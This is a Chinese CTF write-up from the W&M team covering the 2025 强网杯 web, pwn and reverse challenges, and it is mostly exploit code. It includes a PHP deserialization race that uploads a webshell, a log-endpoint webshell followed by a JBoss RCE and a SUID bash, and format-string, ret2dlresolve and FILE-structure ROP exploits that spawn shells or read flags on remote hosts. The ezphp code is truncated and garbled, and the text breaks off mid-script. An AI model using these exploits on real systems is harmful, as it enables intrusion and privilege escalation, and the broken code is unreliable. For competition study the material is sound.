<!-- 来源：https://blog.wm-team.cn/index.php/archives/87/ ｜ 抓取：2026-10-13 17:48 ｜ 发布：2025-11-05 -->
# 强网杯2025 By W&M - W&M Team

> 赛事：2025强网杯S9 ｜ 方向：web ｜ 原文：https://blog.wm-team.cn/index.php/archives/87/
> 发布日期：2025-11-05 ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

## 强网杯2025 By W&M

Web SecretVault ezphp bbjv Yamcs 日志系统

SecretVault

ezphp

bbjv

Yamcs

日志系统

PWN flag-market sockserver Bph

flag-market

sockserver

Bph

REVERSE tradre Buttferfly

tradre

Buttferfly

MISC 谍影重重6.0 Personal Vault The_Interrogation_Room Qcalc cpc legacyOLED 问卷调查 签到

谍影重重6.0

Personal Vault

The_Interrogation_Room

Qcalc

cpc

legacyOLED

问卷调查

签到

CRYPTO Blurred check-little sk ezran

Blurred

check-little

sk

ezran

# Web

## SecretVault

梳理一下每个功能都做了啥：

启动：新建用户admin，uid为0。新建flag这个VaultEntry，user_id是admin的id。VaultEntry采用Fernet加密存到库中

注册：把user的密码哈希和盐存到数据库里

登录：比对密码哈希，如果对上了，则访问内网sign服务，参数为uid，生成一个token。但是这个token是给go鉴权的，go验完之后就用不上了，而给python鉴权的是X-User这个头

dashboard：展示所有与当前user关联的VaultEntry

思路：

看看能不能绕过反向代理，直接从外面访问/sign，生成uid为0的token。看解出速度挺快的，估计就是这样，不会太复杂

访问python服务的时候想办法把X-User: 0带进去

原理是这样

https://blog.csdn.net/2404_88048702/article/details/142996006

如果带一个Connection: close, X-User,

那么后续 req.Header.Set("X-User", "anonymous") 设置的X-User就不会被转发了

## ezphp

查看phpinfo

```
?land=O:4:"test":2:{s:1:"f";s:7:"phpinfo";s:3:"key";s:4:"func";}
```

```
disable_functions
call_user_func_array,call_user_func,create_function,ob_start,passthru,chown,shell_exec,popen,proc_open,pcntl_exec,ini_alter,ini_restore,dl,openlog,syslog,readlink,symlink,popepassthru,pcntl_alarm,pcntl_fork,pcntl_waitpid,pcntl_wait,pcntl_wifexited,pcntl_wifstopped,pcntl_wifsignaled,pcntl_wifcontinued,pcntl_wexitstatus,pcntl_wtermsig,pcntl_wstopsig,pcntl_signal,pcntl_signal_dispatch,pcntl_get_last_error,pcntl_strerror,pcntl_sigprocmask,pcntl_sigwaitinfo,pcntl_sigtimedwait,pcntl_exec,pcntl_getpriority,pcntl_setpriority,imap_open,apache_setenv,
```

这样能触发文件上传

```
O:4:"test":3:{s:8:"readflag";N;s:1:"f";s:4:"test";s:3:"key";s:5:"class";}
```

现在看怎么触发匿名类的readflag的readflag。参考链接： https://www.leavesongs.com/PENETRATION/php-challenge-2023-oct.html

测试代码如下，直接写在解码后的文件里面。

```
$test = "%00readflag/var/www/html/index.php:61$1";
$test=urldecode($test);
$test();
```

然后在readflag的readflag里面加一个输出，测试是否被调用到：

按照p牛的文章打断点

key的值对上了

成功调用内层函数

注意后续的函数名由于计数器会变化，所以打完一次之后就要手动修改函数名，或者重启一次服务，否则就报错： Uncaught Error: Call to undefined function ()

还有一个注意点，就是题目的代码是包裹在eval里面运行的，包裹在eval里的代码有一个单独的文件名：

```
/var/www/html/index.php(1) : eval()\'d code
```

所以要调用函数实际上要这样调用：

```
\0readflag/var/www/html/index.php(1) : eval()\'d code:1$1
```

现在考虑如何绕过include的过滤

尝试竞争

我本地的服务器计数器每打一次+2

题目远程的计数器是这样变的： 1 1 3 3 5 5 7 7...搞不懂

```
import requests, io, time, threading

url = 'http://192.168.109.128:5555/'

def wrap_in_arr(sers: list):
 return 'a:' + str(len(sers)) + ':{' + ''.join(
 [f'i:{i};{sers[i]}' for i in range(len(sers))]
 ) + '}'

tick = -1

def task(payload, lock):
 global tick
 ser1 = 'O:4:"test":3:{s:8:"readflag";N;s:1:"f";s:4:"test";s:3:"key";s:5:"class";}'
 ser2 = 'O:4:"test":3:{s:8:"readflag";N;s:1:"f";s:%s:"\0readflag/var/www/html/index.php(1) : eval()\'d code:1$%s";s:3:"key";s:4:"func";}'
 while True:
 with lock:
 tick += 2
 t = hex(tick)[2:]

 base_len = 54
 print(f'[+] Tick: {t}')
 wrap_in_arred = wrap_in_arr([ser1, ser2 % (base_len + len(t), t)])
 res = requests.post(url, 
 files={'file': ('1.txt', io.BytesIO(payload.encode()))}, 
 params={'land':wrap_in_arred})
 print(res.text)

def check():
 while True:
 time.sleep(5)
 res = requests.get(url + 'shell.php', params={'1':'phpinfo();'})
 if 'PHP Version' in res.text:
 print('[+] Shell is uploaded!')
 print(res.text)
 break

# 创建锁
lock = threading.Lock()

# 两种payload
payloads = ["helloworld", "<?php                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        
?>
```

注意爆出来的种子的前4个数字表示时间和分钟，只有在这1分钟内，这个种子才能用，不然就要换种子

genphar.php

```
<?php
                                                                                                                                                                                                                                                                             ?>");
$phar->compress(Phar::GZ); 
$phar->setStub('
<?php 
;__HALT_COMPILER();
');

?>
```

最终exp

打一次如果不成功就要重启一次

```
import requests, io, time, threading

url = 'https://eci-2zeivhucjzijdd2ynfp6.cloudeci1.ichunqiu.com:80/'

def wrap_in_arr(sers: list):
 return 'a:' + str(len(sers)) + ':{' + ''.join(
 [f'i:{i};{sers[i]}' for i in range(len(sers))]
 ) + '}'

# 1132516815
filename = '516815'
ser1 = 'O:4:"test":3:{s:8:"readflag";s:%s:"%s";s:1:"f";s:4:"test";s:3:"key";s:5:"class";}' %(len(filename), filename)
ser2 = 'O:4:"test":3:{s:8:"readflag";s:%s:"%s";s:1:"f";s:55:"\0readflag/var/www/html/index.php(1) : eval()\'d code:1$1";s:3:"key";s:4:"func";}'%(len(filename), filename)

wrap_in_arred = wrap_in_arr([ser1, ser2])
res = requests.post(url, 
 files={'file': ('1.txt', open('payload.phar.gz', 'rb'))}, 
 params={'land':wrap_in_arred})
print(res.text)
```

打成功了访问shell

最后就是suid提权，看到base64，base64 /flag 就好了。（忘记截图了，懒得再开环境复现了）

## bbjv

看题目意思就是使用SPEL表达式修改user.home属性

flag.txt不在/

在/tmp

## Yamcs

ai说这配置文件可控就能R。

点点点发现直接能自定义。环境不出网抛错带回显

## 日志系统

源码

```
<?php
$queryString = $_SERVER['QUERY_STRING'] ?? '';
if (empty($queryString)) {
 exit("未检测到任何 GET 参数。");
}
if (strpos($queryString, '%') !== false) {
 exit("非法请求：GET 参数中不允许包含 '%' 字符。");
}
$params = explode('&', $queryString);
$expectedOrder = ['timestamp[year]', 'timestamp[month]', 'timestamp[day]'];
$foundKeys = [];
$duplicates = [];
$values = [];

foreach ($params as $param) {
 $parts = explode('=', $param, 2);
 $key = urldecode($parts[0]);
 $value = isset($parts[1]) ? urldecode($parts[1]) : '';

 if (preg_match('/^timestamp\[[a-zA-Z]+\]$/', $key)) {
 if (in_array($key, $foundKeys)) {
 $duplicates[] = $key;
 } else {
 $foundKeys[] = $key;
 }
 $values[$key] = $value;
 }
}

$missing = array_diff($expectedOrder, $foundKeys);
$extra = array_diff($foundKeys, $expectedOrder);

if (!empty($duplicates)) {
 exit("检测到重复的参数：" . implode(', ', array_unique($duplicates)));
}
if (!empty($missing)) {
 exit("缺少参数：" . implode(', ', $missing));
}
if (!empty($extra)) {
 exit("含有多余参数：" . implode(', ', $extra));
}
if ($foundKeys !== $expectedOrder) {
 exit("参数顺序错误，应为：" . implode(' → ', $expectedOrder) . "。当前为：" . implode(', ', $foundKeys));
}
foreach ($expectedOrder as $k) {
 if (!isset($values[$k]) || !ctype_digit($values[$k])) {
 exit("参数 {$k} 必须为纯数字，当前为：" . ($values[$k] ?? '未提供'));
 }
}
$content = $_POST['content'] ?? '';
if (trim($content) === '') {
 exit("未检测到 POST 内容（content）。");
}

$dir = __DIR__ . '/upload';
if (!is_dir($dir)) mkdir($dir, 0777, true);

$year = $_GET['timestamp']['year'];
$month = $_GET['timestamp']['month'];
$day = $_GET['timestamp']['day'];
$filename = $dir."/".$year.$month.$day;
if (file_put_contents($filename, $content . PHP_EOL, FILE_APPEND | LOCK_EX) === false) {
 exit("写入文件失败");
}

echo "日志保存成功";
?>
```

正则匹配缺陷+php宽容解析 上传webshell /upload/2025101.php

套娃

暂时无法在飞书文档外展示此内容

openjdk version "1.8.0_462"

```
(www-data:/var/www/html/upload) $ ./busybox netstat -at | grep LISTEN
tcp 0 0 0.0.0.0:8083 0.0.0.0:* LISTEN 
tcp 0 0 0.0.0.0:43321 0.0.0.0:* LISTEN 
tcp 0 0 0.0.0.0:4446 0.0.0.0:* LISTEN 
tcp 0 0 0.0.0.0:39071 0.0.0.0:* LISTEN 
tcp 0 0 0.0.0.0:33825 0.0.0.0:* LISTEN 
tcp 0 0 0.0.0.0:44419 0.0.0.0:* LISTEN 
tcp 0 0 0.0.0.0:44965 0.0.0.0:* LISTEN 
tcp 0 0 0.0.0.0:1098 0.0.0.0:* LISTEN 
tcp 0 0 0.0.0.0:rmiregistry 0.0.0.0:* LISTEN 
tcp 0 0 :::http :::* LISTEN 
start infoscan
localhost:80 open
localhost:1099 open
localhost:8083 open
[*] alive ports len is: 3
start vulscan
[*] WebTitle http://localhost:8083 code:404 len:0 title:None
[*] WebTitle http://localhost code:200 len:1112 title:日志输入
已完成 3/3
[*] 扫描结束,耗时: 1.019857496s
```

不出网

2025-10-19 07:12:22,455 WARN [org.jboss.deployment.scanner.URLDeploymentScanner] Scan URL, caught java.io.FileNotFoundException: Not pointing to a directory, url: file:/opt/jboss-4.2.3.GA/server/default/deploy/

2025-10-19 07:12:27,455 WARN [org.jboss.deployment.scanner.URLDeploymentScanner] Scan URL, caught java.io.FileNotFoundException: Not pointing to a directory, url: file:/opt/jboss-4.2.3.GA/server/default/deploy/

jboss没有deploy文件夹 远程就没有

使用suo5内网代理，proxychains4 msfconsole -n

使用exploit/multi/misc/jboss_remoting_unified_invoker_rce进行命令执行。（只能打一次，第二次需要重启靶机jboss）

给自己建一个suid的bash，方便后续操作。

搜索120分钟内修改的文件找到flag。

flag路径：/etc/ibdcjdajij/ibdcjdajij/ibdcjdajij/ibdcjdajij/ibdcjdajij/fl444444g

# PWN

## flag-market

Bss上的溢出，可以修改到printf的字符串，从而达到格串

第一次用两次格串修改exit为main重启

同时泄露

第二次重启后改printf为system，即可

```
#!/usr/bin/env python3
from pwncli import *

context.terminal = ["tmux", "splitw", "-h", "-l", "130"]
local_flag = sys.argv[1] if len(sys.argv) == 2 else 0

gift.elf = ELF(elf_path := './chall')
if local_flag == "remote":
 addr = '59.110.229.107 28694'
 ip, port = re.split(r'[\s:]+', addr)
 gift.io = remote(ip, port)
else:
 gift.io = process(elf_path)
gift.remote = local_flag in ("remote", "nodbg")
init_x64_context(gift.io, gift, log_level='warn')
libc = load_libc()

cmd = '''
 b *0x4014BC
 c
'''
sla(b'2.exit', b'1')
sla(b'how much you want to pay?', b'255')
ru(b'opened user.log, please report:')
payload = '%c' * 24 + f'%{0x404090 - 0x18}c%lln%{0xBF70}c%{0x139B}c%34$hn#%25$p#%24$p#'
sl(b'a' * 0x100 + payload.encode())
sla(b'2.exit', b'1')
sla(b'how much you want to pay?', b'2')
ru(b'#0x')
libc_base = int(ru(b'#', drop=True), 16) - 0x2A1CA
set_current_libc_base_and_log(libc_base)
stack = int(ru(b'#', drop=True), 16)
leak_ex2(stack)

launch_gdb(cmd)
sla(b'2.exit', b'2')
ru(b'welcome to flag market!\n')
sla(b'2.exit', b'1')
sla(b'how much you want to pay?', b'255')
ru(b'opened user.log, please report:')
payload = '%c' * 44 + f'%{0x40 - 0x2C}c%hhn%{(libc.sym.system & 0xFFFFFFFF) - 0x40}c%54$n'
payload = payload.encode()
sl(b'a' * 0x100 + payload)
sla(b'2.exit', b'1')
sla(b'how much you want to pay?', b'2')

sla(b'2.exit', b'2')
ru(b'welcome to flag market!\n')
sla(b'2.exit', b'1')
sla(b'how much you want to pay?', b'255')
ru(b'opened user.log, please report:')
sl(b'a' * 0x100 + b'/bin/sh\x00')
sla(b'2.exit', b'1')
sla(b'how much you want to pay?', b'2')

ia()
```

## sockserver

首先是add函数只根据idx来决定能否add，dele中是直接--idx，就会让add覆盖到idx和ptr指针

然后伪造idx结构体，利用main的这处gadget实现任意写

在ptr+8伪造bss，然后dele ptr，让ptr变成bss

随后在bss上伪造linkmap，和修改gethostname的got为got[3]

图中dest可控，利用ret2dl将其改成system即可

```
#!/usr/bin/env python3
from pwncli import *
from typing import Iterable, Optional, Tuple
import threading
from queue import Queue

def make_connect_payload_ipv4(ip: str, port: int) -> bytes:
 if not (0 <= port <= 65535):
 raise ValueError("port out of range")
 return b'\x05\x01\x00\x01' + socket.inet_aton(ip) + struct.pack('!H', port)

def make_connect_payload_domain(host: str, port: int) -> bytes:
 host_bytes = host.encode('ascii')
 if len(host_bytes) > 255:
 raise ValueError("domain too long")
 if not (0 <= port <= 65535):
 raise ValueError("port out of range")
 return b'\x05\x01\x00\x03' + bytes([len(host_bytes)]) + host_bytes + struct.pack('!H', port)

def get_ret2dl_data(fake_link_map_addr, got_solved_addr, system_base, solved_base):
 offset = system_base - solved_base

 fake_Elf64_Dyn = b""
 fake_Elf64_Dyn += p64(0) # d_tag 从link_map中找.rel.plt不需要用到标签， 随意设置
 fake_Elf64_Dyn += p64(fake_link_map_addr + 0x18) # d_ptr 指向伪造的Elf64_Rela结构体，由于reloc_offset也被控制为0，不需要伪造多个结构体

 fake_Elf64_Rela = b""
 fake_Elf64_Rela += p64(fake_link_map_addr - offset) # r_offset rel_addr = l->addr+reloc_offset，
 # 直接指向fake_link_map所在位置令其可读写就行，offset为指向的需要的函数距离可得真实地址的函数的偏移
 fake_Elf64_Rela += p64(7) # r_info index设置为0，最后一字节必须为7
 fake_Elf64_Rela += p64(0) # r_addend 随意设置

 fake_Elf64_Sym = b""
 fake_Elf64_Sym += p32(0) # st_name 随意设置
 fake_Elf64_Sym += b'AAAA' # st_info, st_other, st_shndx st_other非0以避免进入重定位符号的分支
 fake_Elf64_Sym += p64(got_solved_addr - 8) # st_value 已解析函数的got表地址-8，-8体现在汇编代码中，原因不明
 fake_Elf64_Sym += p64(0) # st_size 随意设置

 fake_link_map_data = b""
 # 如果offset为负数使用补码
 if offset < 0:
 fake_link_map_data += p64(2**64 + offset) # l_addr，伪造为两个函数的地址偏移值的补码（为负时）
 else:
 fake_link_map_data += p64(offset) # l_addr，伪造为两个函数的地址偏移值

 fake_link_map_data += fake_Elf64_Dyn
 fake_link_map_data += fake_Elf64_Rela
 fake_link_map_data += fake_Elf64_Sym
 fake_link_map_data += b'\x00' * 0x20
 fake_link_map_data += p64(fake_link_map_addr) # DT_STRTAB 设置为一个可读的地址
 fake_link_map_data += p64(fake_link_map_addr + 0x30) # DT_SYMTAB 指向对应结构体数组的地址
 fake_link_map_data += b"/bin/sh\x00"
 fake_link_map_data += b'\x01' * 0x78
 fake_link_map_data += p64(fake_link_map_addr + 0x8) # DT_JMPREL 指向对应数组结构体的地址

 return fake_link_map_data

context.terminal = ["tmux", "splitw", "-h", "-l", "130"]
local_flag = sys.argv[1] if len(sys.argv) == 2 else 0

gift.elf = ELF(elf_path := './sockserver')
if local_flag == "remote":
 addr = ''
 ip, port = re.split(r'[\s:]+', addr)
 gift.io = remote(ip, port)
else:
 gift.io = process(elf_path)
gift.remote = local_flag in ("remote", "nodbg")
init_x64_context(gift.io, gift)
libc = load_libc()

cmd = '''
 b *0x402552
 # add

 b *0x401EBB
 # case 5

 b *0x40280A
 # delete

 b *0x40192A
 # exit

 b *0x4017DE
 ida
 set $h = (void *)0x405140
 set $i = (void *)0x405460
 # dir /mnt/f/Documents/CTF/glibc/glibc-2.35
 c
'''

ip = '127.0.0.1'
port = 1080

addr = '39.106.45.147 22541'
ip, port = re.split(r'[\s:]+', addr)

def add(content):
 p = remote(ip, port)
 p.send(b'\x05\x01\x03')
 p.recvuntil(b'\x05\x03')
 p.recvuntil(b'\x05\x00')
 p.send(content)
 r = p.recv(2)
 log_ex(f'res: {r}')
 p.close()
 if r != b'\x05\x00':
 warn_ex('add failed')
 return r

def delete(content):
 p = remote(ip, port)
 p.send(b'\x05\x01\x04')
 p.recvuntil(b'\x05\x04')
 p.recvuntil(b'\x05\x01')
 p.send(content)
 log_ex(f'res: {p.recv(2)}')
 p.close()

start = time.perf_counter()
for i in range(0x64):
 add(f'{i+1:03d}')

# num_threads = 0x8
# adds_per_thread = 0xC
# total_items = num_threads * adds_per_thread

# q = Queue()
# for i in range(1, total_items + 1):
# q.put(f"{i:03d}")

# def _add_worker():
# for _ in range(adds_per_thread):
# try:
# item = q.get_nowait()
# except Exception:
# break
# add(item)
# q.task_done()

# threads = [threading.Thread(target=_add_worker, daemon=True) for _ in range(num_threads)]
# for t in threads:
# t.start()
# q.join()
# for t in threads:
# t.join(timeout=5)

for i in range(2):
 p = remote(ip, port)
 p.send(b'\x05\x01\x04')
 p.recvuntil(b'\x05\x04')
 p.close()

p = remote(ip, port)
p.send(b'\x05\x01\x05')
p.recvuntil(b'\x05\x05')
p.recvuntil(b'\x05\x01')
p.send(b'001\x00')
p.send(make_connect_payload_ipv4('127.0.0.1', 8081))
p.close()

# add(flat([0, 0xA8, (0x405098 - 0x40547C) // 4, 0x401410 - 1]))
# add('200\x00')
add(flat([0, 0x63, (0x405008 - 0x40547C) // 4, 0x405900 - 1]))
add(flat([0, 0x63, (0x40500C - 0x40547C) // 4, 0 - 1]))
add(flat([0, 0x63, (0x405070 - 0x40547C) // 4, 0x401030 - 1]))
add(flat([0, 0x66, (0x405470 - 0x40547C) // 4, 0x405900 - 0x3C0 - 1]))
# add(b'inkey\x00')
delete(b'b\x00')

payload = get_ret2dl_data(0x405900, 0x405098, libc.sym.system, libc.sym.malloc)
add(payload)

launch_gdb(cmd)
p = remote(ip, port)
p.send(b'\x05\x01\x05')
p.recvuntil(b'\x05\x05')
p.recvuntil(b'\x05\x01')
p.send(b'001\x00')
p.send(b'\x05\x01\x00\x03' + p8(0x30) + b'cat /home/ctf/flag>/home/ctf/web/flag.html'.ljust(0x30, b'\x00') + p16(8081))
p.close()

# p = remote(ip, port)
# p.send(b'\x05\x01\x01')
# p.recvuntil(b'\x05\x01')
end = time.perf_counter()
print(f"耗时 {end - start:.6f} s")
# sleep(15)

# context.log_level = 'debug'
# add(b'001\x00')
# p.send(make_connect_payload_ipv4('127.0.0.1', 8081))
# p.recvuntil(b'\x05\x00')
# log_ex(f'res: {p.recv()}')
# payload = b"GET /flag.html HTTP/1.1\r\n" b"Host: 127.0.0.1:8081\r\n" b"Connection: close\r\n" b"User-Agent: exp/1.0\r\n" b"Accept: */*\r\n" b"\r\n"
# p.send(payload)
# log_ex(f'res: {p.recv(timeout=99999999)}')
# log_ex(f'res: {p.recv(timeout=99999999)}')
# p.interactive()

ia()
```

利用case 5，和后台的httpserver交互，拿到flag.html

```
#!/usr/bin/env python3
from pwncli import *
from typing import Iterable, Optional, Tuple
import threading
from queue import Queue

def make_connect_payload_ipv4(ip: str, port: int) -> bytes:
 if not (0 <= port <= 65535):
 raise ValueError("port out of range")
 return b'\x05\x01\x00\x01' + socket.inet_aton(ip) + struct.pack('!H', port)

def make_connect_payload_domain(host: str, port: int) -> bytes:
 host_bytes = host.encode('ascii')
 if len(host_bytes) > 255:
 raise ValueError("domain too long")
 if not (0 <= port <= 65535):
 raise ValueError("port out of range")
 return b'\x05\x01\x00\x03' + bytes([len(host_bytes)]) + host_bytes + struct.pack('!H', port)

context.terminal = ["tmux", "splitw", "-h", "-l", "130"]
local_flag = sys.argv[1] if len(sys.argv) == 2 else 0

gift.elf = ELF(elf_path := './sockserver')
if local_flag == "remote":
 addr = ''
 ip, port = re.split(r'[\s:]+', addr)
 gift.io = remote(ip, port)
else:
 gift.io = process(elf_path)
gift.remote = local_flag in ("remote", "nodbg")
init_x64_context(gift.io, gift)
libc = load_libc()

cmd = '''
 b *0x402275
 # case 5
 b *0x4018D8
 ida
 set $h = (void *)0x405140
 set $i = (void *)0x405460
 # dir /mnt/f/Documents/CTF/glibc/glibc-2.35
 c
'''

ip = '127.0.0.1'
port = 1080

addr = '39.106.45.147 22541'
ip, port = re.split(r'[\s:]+', addr)

def add(content):
 p = remote(ip, port)
 p.send(b'\x05\x01\x03')
 p.recvuntil(b'\x05\x03')
 p.recvuntil(b'\x05\x00')
 p.send(content)
 r = p.recv(2)
 log_ex(f'res: {r}')
 p.close()
 if r != b'\x05\x00':
 warn_ex('add failed')
 return r

launch_gdb(cmd)
add(b'001\x00')
p = remote(ip, port)
p.send(b'\x05\x01\x05')
p.recvuntil(b'\x05\x05')
p.recvuntil(b'\x05\x01')
p.send(b'001\x00')
p.recvuntil(b'\x05\x00')
p.send(make_connect_payload_ipv4('127.0.0.1', 8081))
p.recvuntil(b'\x05\x00')
payload = b"GET /flag.html HTTP/1.1\r\n" b"Host: 127.0.0.1:8081\r\n" b"Connection: close\r\n" b"User-Agent: exp/1.0\r\n" b"Accept: */*\r\n" b"\r\n"
p.send(payload)
# log_ex(f'res: {p.recv(timeout=99999999)}')
# log_ex(f'res: {p.recv(timeout=99999999)}')
p.interactive()

# ia()
```

## Bph

当malloc的size非常大时就会分配失败，这个时候就可以利用下面这个地方任意偏移null，偏移为size

后面打法类似于r3ctf2023的null，改stdin来实现任意地址写

libc可以从前面token的栈那未初始化栈泄露

后面劫持_IO_2_1_stdout_打orw即可（rop写死我了）

```
from pwn import *
from LibcSearcher import *
from ctypes import *
from struct import pack
import numpy as np
import base64
from bisect import *
from Crypto.Util.number import *

# p = process(["./ld-linux-x86-64.so.2", "./pwn"],
 # env={"LD_PRELOAD":"./libc.so.6"})
# p = process(['./libc.so','./pwn'])
# p = process('./pwn')
p = remote("39.106.40.37", 36905)
# p=remote('chal.competitivecyber.club',5001)
# p = process(['qemu-mipsel','-g','1234','-L','/usr/mipsel-linux-gnu','./pwn'])
context(arch='amd64', os='linux', log_level='debug')
# context.terminal = ['tmux','splitw','-h']
context.terminal = ['wt.exe', '-w', "0", "sp", "-d", ".", "wsl.exe", "-d", "Ubuntu-22.04", "bash", "-c"]
# context.terminal = ['wt.exe', '-w', "0", "sp", "-d", ".", "wsl.exe", "-d", "Ubuntu-20.04", "bash", "-c"]
elf = ELF('./pwn')
libc = ELF('./libc.so.6')
# ld = ELF('./ld-linux-x86-64.so.2')

def lg(buf):
 log.success(f'\033[33m{buf}:{eval(buf):#x}\033[0m')

def menu(index):
 p.recvuntil('Choice: ')
 p.sendline(str(index))

def add(size, content=b'1'):
 menu(1)
 p.recvuntil('Size:')
 p.sendline(str(size))

def search_IO_wfile_jumps_maybe_mmap():
 global libc,libc_base
 a = list(libc.search(p64(libc.symbols['_IO_wfile_overflow'])))
 b = list(libc.search(p64(libc.symbols['_IO_file_close'])))
 ans = []
 result = 0
 for i in a:
 for j in b:
 if abs(i - j) == 0x70 and i - 24 not in ans:
 ans.append(i - 24)
 log.success(f"{' '.join(map(lambda x: hex(x + libc_base), ans))} may be the address of _IO_wfile_jumps_maybe_mmap")
 if (u64(libc.read(ans[0] + 0x20,0x8)) + libc_base) == (libc.symbols['_IO_wfile_underflow'] + libc_base):
 result = ans[1]
 else:
 result = ans[0]
 log.success(f'_IO_wfile_jumps_maybe_mmap:{result+libc_base:#x}')
 return result + libc_base

def search_IO_file_jumps():
 global libc,libc_base
 IO_file_jumps = libc.symbols['_IO_file_jumps']
 IO_str_underflow = libc.symbols['_IO_str_underflow']
 IO_str_underflow_ptr = list(libc.search(p64(IO_str_underflow)))
 IO_str_jumps = IO_str_underflow_ptr[bisect_left(IO_str_underflow_ptr, IO_file_jumps + 0x20)] - 0x20 + libc_base
 log.success(f'IO_str_jumps:{IO_str_jumps:#x}')
 return IO_str_jumps

p.recvuntil('Please input your token:')
p.send(b'a'*0x28)
p.recvuntil(b'a'*0x28)
libc_base = u64(p.recv(6).ljust(8,b"\x00")) - 0xaddae
lg("libc_base")

# gdb.attach(p)
menu(1)
p.recvuntil('Size:')
p.sendline(str(libc_base+0x203918+1))

heap_base = libc_base + 0x246000

IO_str_jumps = search_IO_file_jumps()
_IO_default_xsgetn = IO_str_jumps + 0x40
_IO_default_xsputn = IO_str_jumps + 0x38
_IO_wfile_jumps_maybe_mmap=search_IO_wfile_jumps_maybe_mmap()

fake_file = flat({
 0x0: 0x8000, # disable lock
 0x38: libc_base + libc.symbols["_IO_2_1_stdout_"], # _IO_buf_base
 0x40: libc_base + libc.symbols["_IO_2_1_stdout_"] + 0x1c8, # _IO_buf_end
 0x70: 0, # _fileno
 0xa0: libc_base + libc.symbols["_IO_2_1_stdout_"] + 0x100, # +0xe0可写即可
 0xc0: p32(0xffffffff), # _mode < 0
 0xd8: _IO_wfile_jumps_maybe_mmap - 0x18,
}, filler=b"\x00") + b'\x00'*0x500 + b'/flag\x00\x00\x00\x00'

old_value = libc_base + 0x203963
_IO_2_1_stderr_ = libc_base + libc.symbols['_IO_2_1_stderr_']
_IO_2_1_stdout_ = libc_base + libc.symbols['_IO_2_1_stdout_']
_IO_2_1_stdin_ = libc_base + libc.symbols['_IO_2_1_stdin_']
lg("_IO_2_1_stderr_")
lg("_IO_2_1_stdout_")
lg("_IO_2_1_stdin_")
payload = p64(old_value)*3 + p64(_IO_2_1_stdout_) + p64(_IO_2_1_stdout_+len(fake_file))

p.recvuntil('Content:')
p.send(b'0')
p.recvuntil('Choice:')
p.send(payload)
p.recvuntil('Choice:')

# pause(1)

p.send(fake_file)
pause(1)
p.send(flat({
 0x8: libc_base+libc.symbols["_IO_2_1_stdout_"],
 0x38: libc_base+libc.symbols["_IO_2_1_stdout_"] - 0x1c8 + 0xc8, # _IO_buf_base
 0x40: libc_base+libc.symbols["_IO_2_1_stdout_"] + 0x1c8, # _IO_buf_end
 0xa0: libc_base+libc.symbols["_IO_2_1_stdout_"] + 0xe0, 
 0xc0: p32(0xffffffff),

 0xd8: _IO_default_xsputn - 0x90, # vtable
 0x28: libc_base+libc.symbols["_IO_2_1_stdout_"] - 0x1c8, # _IO_write_ptr
 0x30: libc_base+libc.symbols["_IO_2_1_stdout_"], # _IO_write_end

 0xe0: {
 0xe0: _IO_wfile_jumps_maybe_mmap 
 }
}, filler=b"\x00"))

flag = 0x204ba0 + libc_base

pop_rdi_ret = libc_base + 0x000000000010f78b
pop_rsi_ret = libc_base + 0x0000000000110a7d
pop_rbx_ret = libc_base + 0x00000000000586e4
mov_rdx_rbx_pop_3_ret = libc_base + 0x00000000000b0133
pop_rax_ret = libc_base + 0x00000000000dd237
syscall_ret = libc_base + 0x0000000000098fb6
pop_rcx_ret = libc_base + 0x00000000000a877e

pause(1)
p.send(flat({
 0: pop_rax_ret,
 0x8: 257,
 0x10: pop_rdi_ret,
 0x18: 0xFFFFFFFFFFFFFF00,
 0x20: pop_rsi_ret,
 0x28: flag,
 0x30: pop_rbx_ret,
 0x38: 0,
 0x40: mov_rdx_rbx_pop_3_ret,
 0x48: 0,
 0x50: 0,
 0x58: 0,
 0x60: pop_rcx_ret,
 0x68: 0,
 0x70: syscall_ret,

 0x78: pop_rax_ret,
 0x80: 0,
 0x88: pop_rdi_ret,
 0x90: 3,
 0x98: pop_rsi_ret,
 0xa0: flag + 0x10,
 0xa8: pop_rbx_ret,
 0xb0: 0x30,
 0xb8: mov_rdx_rbx_pop_3_ret,
 0xc0: 0,
 0xc8: 0,
 0xd0: 0,
 0xd8: syscall_ret,

 0xe0: pop_rax_ret,
 0xe8: 1,
 0xf0: pop_rdi_ret,
 0xf8: 1,
 0x1c8-0xc8: {
 0x0: syscall_ret,
 0x38: libc_base+libc.symbols["_IO_2_1_stdout_"] - 0x1c8 + 0xc8, # _IO_buf_base
 0x40: libc_base+libc.symbols["_IO_2_1_stdout_"] + 0x1c8, # _IO_buf_end
 0xa0: libc_base+libc.symbols["_IO_2_1_stdout_"] + 0xe0, 
 0xc0: p32(0xffffffff),

 0xd8: _IO_default_xsgetn - 0x90, # vtable
 0x08: libc_base+libc.symbols["_IO_2_1_stdout_"] - 0x1c8, # _IO_read_ptr
 0x10: libc_base+libc.symbols["_IO_2_1_stdout_"] + (0x1c8 - 0xc8), # _IO_read_end

 0xe0: {
 0xe0: _IO_wfile_jumps_maybe_mmap
 }
 }
}, filler=b"\x00"))

p.interactive()
```

# REVERSE

## tradre

父子进程+ptrace断点虚拟机

子进程调用函数，包含一堆__debugpoint，触发断点时被父进程检测到

不能用软断，会影响原预制Int3的断点，[RIP-1] == 0xCC

frida脚本：

```
import os
import threading

from frida_tools.application import Reactor

import frida

class Application:
 def __init__(self):
 self._stop_requested = threading.Event()
 self._reactor = Reactor(run_until_return=lambda reactor: self._stop_requested.wait())

 self._device = frida.get_local_device()
 self._sessions = set()

 self._device.on("child-added", lambda child: self._reactor.schedule(lambda: self._on_child_added(child)))
 self._device.on("child-removed", lambda child: self._reactor.schedule(lambda: self._on_child_removed(child)))
 self._device.on("output", lambda pid, fd, data: self._reactor.schedule(lambda: self._on_output(pid, fd, data)))

 def run(self):
 self._reactor.schedule(lambda: self._start())
 self._reactor.run()

 def _start(self):
 argv = ["./tradre"]
 env = {
 "BADGER": "badger-badger-badger",
 "SNAKE": "mushroom-mushroom",
 }
 print(f"✔ spawn(argv={argv})")
 pid = self._device.spawn(argv, env=env, stdio="pipe")
 self._instrument(pid)

 def _stop_if_idle(self):
 if len(self._sessions) == 0:
 self._stop_requested.set()

